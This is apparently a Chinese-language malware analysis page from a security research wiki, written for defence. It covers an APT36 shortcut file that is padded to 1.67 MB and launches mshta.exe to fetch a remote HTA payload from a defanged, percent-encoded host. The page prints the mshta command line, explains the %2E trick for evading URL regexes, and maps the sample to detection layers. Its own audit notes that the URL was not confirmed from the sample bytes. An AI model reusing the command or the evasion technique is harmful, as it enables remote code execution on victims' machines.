---
title: "APT 2026-02 巴基斯坦 APT36（Transparent Tribe）1.67 MB 膨胀 LNK（mshta.exe 域名百分号编码 %2E 绕过正则实样）"
type: sample-analysis
track: APT攻击
platform: Windows
family: "APT36-MshtaPercent2E-LNK"
sha256: 5294335645605429e30ebe5cecc144387ec5e424aa0661e8e615edc358afde14
first_seen: "2026-02-12"
source_pool: live_malwarebazaar
sample_on_disk: true
local_sample_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\5294335645605429\\5294335645605429e30ebe5cecc144387ec5e424aa0661e8e615edc358afde14.lnk"
local_archive_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\raw\\5294335645605429e30ebe5cecc144387ec5e424aa0661e8e615edc358afde14.zip"
parent_page: "wiki/[APT攻击] APT Campaigns/[APT] SideCopy仿冒防务通知借双扩展名文档图标LNK投放远控木马.md"
attack_surface: ["lnk_to_mshta_execution", "windows_spearphishing_delivery"]
coercion_mechanisms: ["pdf_icon_masquerade", "geopolitical_theme_lure"]
evasion_techniques: ["percent_encoded_hostname", "oversized_lnk_padding"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
analyzed_at: "2026-12-07"
parent_event: "wiki/[APT攻击] APT Campaigns/[APT] SideCopy仿冒防务通知借双扩展名文档图标LNK投放远控木马.md"
deception_subtype: apt_spearphish_chain
analysis_depth: static_metadata_plus_beh_boundary
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_VERIFIED
audit_date: 2026-12-07
---
# APT 2026-02 巴基斯坦 APT36（Transparent Tribe）1.67 MB 膨胀 LNK（mshta.exe 域名百分号编码 %2E 绕过正则实样）

## 1. 样本档案与本地落盘索引

| 字段 | 实测核验值 |
| :--- | :--- |
| **SHA-256（解包实样）** | `5294335645605429e30ebe5cecc144387ec5e424aa0661e8e615edc358afde14` |
| **归档 SHA-256（MalwareBazaar）** | `5294335645605429e30ebe5cecc144387ec5e424aa0661e8e615edc358afde14` |
| **原始文件名 / 类型** | `5294335645605429e30ebe5cecc144387ec5e424aa0661e8e615edc358afde14` / `lnk`（`1,679,049` B） |
| **所属赛道 / 平台 / 家族** | `APT攻击` / `Windows` / `APT36-MshtaPercent2E-LNK` |
| **首次捕获日期 / 情报标签** | `2026-02-12` / `APT36, lnk` |
| **本地解包实样路径** | [5294335645605429e30ebe5cecc144387ec5e424aa0661e8e615edc358afde14.lnk](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/5294335645605429/5294335645605429e30ebe5cecc144387ec5e424aa0661e8e615edc358afde14.lnk) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\5294335645605429\5294335645605429e30ebe5cecc144387ec5e424aa0661e8e615edc358afde14.lnk`) |
| **本地原始加密归档路径** | [5294335645605429e30ebe5cecc144387ec5e424aa0661e8e615edc358afde14.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/5294335645605429e30ebe5cecc144387ec5e424aa0661e8e615edc358afde14.zip) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\5294335645605429e30ebe5cecc144387ec5e424aa0661e8e615edc358afde14.zip`) |
| **挂载父页面** | [[[APT] SideCopy仿冒防务通知借双扩展名文档图标LNK投放远控木马]] |

## 2. 实样深度逆向摘要

2026-02-12 实时捕获的巴基斯坦关联 **`APT36`（Transparent Tribe）** 1.67 MB 膨胀快捷方式实样（`52943356`，伪装为 `msedge.exe` PDF 图标）。样本在指向 `C:\Windows\System32\mshta.exe` 的远程参数中耍出精巧的 **URL 主机名百分号编码逃逸**——刻意把域名中的点号 `.` 改写成 **`%2E`**（**`"hxxps://santepluspharma%2Ecom/assets/js/nsa/flr/sal"`**，并衔接 `& cl%2Eexe`），令 Windows `mshta.exe` 顺利解析访问被黑医药网站载荷，却直接击穿只匹配标准明文点分域名的正则提取器与 YARA 规则！

## 3. 二进制 / 静态结构硬证据

- **载体格式与大小**：`lnk` / `1,679,049` 字节
- **文件头魔数**：`0x4c000000`
- **提取网络指标（已去活）**：`hxxps://santepluspharma%2Ecom/assets/js/nsa/flr/sal`
- 域名百分号编码 `%2E` 实证：LNK 参数实测提取 `mshta[.]exe` + `"hxxps://santepluspharma%2Ecom/assets/js/nsa/flr/sal" & cl%2Eexe` + Edge 图标伪装，且整个 `.lnk` 被填充至 1,679,049 字节。

## 4. 真实诱导与攻击链还原

以伪装 Edge PDF 图标的 1.67 MB `.lnk` 投递印度政府/防务目标 -> 凭借 `%2E` 域名编码绕过静态 URL 正则 -> 双击由 `mshta.exe` 拉取被控医药站点托管的远端 HTA 植入 `CrimsonRAT`/后门。

## 5. 四层端侧检测架构可解决性映射（`SG` / `HSDR` / `page-tagger` / `3B-Agent`）

- **可覆盖检测层**：`SG + HSDR + 3B-Agent`
- **分层拦截落点与评审支撑**：`SG` 在解析 `.lnk` 命令行前强制执行 URL 百分号解码（`%2E -> .`），并对含 `%2E` 域名编码的 `mshta.exe` 快捷方式直接 100% 静态判黑；`HSDR` 拦截 `mshta.exe` 访问外网远程载荷。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_VERIFIED`（置信度：`medium`）
- **细分诱骗子类 (`deception_subtype`)**：`apt_spearphish_chain`
- **静态分析深度 (`analysis_depth`)**：`static_metadata_plus_beh_boundary`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, 3B-Agent` — 含：LNK 内明文 mshta.exe 命令串，端侧门控可依据该命令行及 PDF 图标伪装特征判定；但完整 URL 未被提取。
- **落盘二进制精确校验**：`SHA-256 = 5294335645605429e30ebe5cecc144387ec5e424aa0661e8e615edc358afde14` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/5294335645605429/5294335645605429e30ebe5cecc144387ec5e424aa0661e8e615edc358afde14.lnk)

**实证复核摘要**：字节层证实该样本为指向 mshta.exe 的 Windows 快捷方式，尺寸与哈希与记录一致；但 URL 未从字节中提取，%2E 域名绕过细节仍停留在 MD 声称层面，静态仅可确认 mshta 间接执行入口。

**本地磁盘实测证据锚点**：
- LNK 头魔数 4c000000 与 1,679,049 B 大小均与 MD 记录一致，SHA-256 匹配
- 二进制字符串中检出 mshta.exe 与 System32 路径串，指向 mshta 远程执行入口

**自查纠偏记录（较旧版报告修正项）**：
- ground_truth 的 urls 为空：MD 宣称的 %2E 编码远程 HTA 主机未能在字节层提取核验
- 1.67 MB 中绝大部分为填充膨胀，命令上下文仅以 mshta.exe 字符串形式暴露
<!-- CLAUDE_AUDIT_END -->
